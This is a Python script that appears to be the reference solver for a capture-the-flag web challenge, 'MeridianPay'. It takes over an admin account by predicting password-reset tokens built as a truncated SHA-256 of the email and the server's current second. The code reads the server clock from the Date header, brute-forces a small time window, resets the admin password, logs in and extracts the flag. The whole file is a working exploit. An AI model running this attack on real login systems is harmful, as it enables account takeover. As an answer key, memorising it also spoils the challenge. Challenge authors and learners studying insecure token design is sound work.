#!/usr/bin/env python3
"""
Reference solver for MeridianPay - predictable password reset tokens.
Usage: python3 solve.py http://HOST:8006

1. request a reset for the admin (we never see the email)
2. read the server clock from the response Date header
3. the token is sha256(f"{email}:{second}")[:20] with no secret, so recompute it
   for a small window of seconds and submit each until the reset succeeds
4. log in as admin and read the flag
"""
import hashlib
import sys
from email.utils import parsedate_to_datetime

import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8006").rstrip("/")
ADMIN = "treasury.ops@meridianpay.example"
NEWPW = "pwned-by-ctf-123"
s = requests.Session()


def token_for(email, second):
    return hashlib.sha256(f"{email}:{second}".encode()).hexdigest()[:20]


# 1 + 2: trigger the reset and capture the server's clock
r = s.post(BASE + "/forgot", data={"email": ADMIN})
server_epoch = int(parsedate_to_datetime(r.headers["Date"]).timestamp())

# 3: recompute the token across a small window and try each
done = False
for delta in range(-5, 6):
    tok = token_for(ADMIN, server_epoch + delta)
    rr = s.post(BASE + "/reset", data={"email": ADMIN, "token": tok, "password": NEWPW})
    if "Password updated" in rr.text:
        print(f"[+] reset accepted with second offset {delta:+d}, token {tok}")
        done = True
        break
if not done:
    sys.exit("could not predict token - widen the window")

# 4: log in as admin and grab the flag
s.post(BASE + "/login", data={"email": ADMIN, "password": NEWPW})
dash = s.get(BASE + "/dashboard").text
import re
m = re.search(r"flag\{[^}]+\}", dash)
print(m.group(0) if m else "logged in but no flag found")
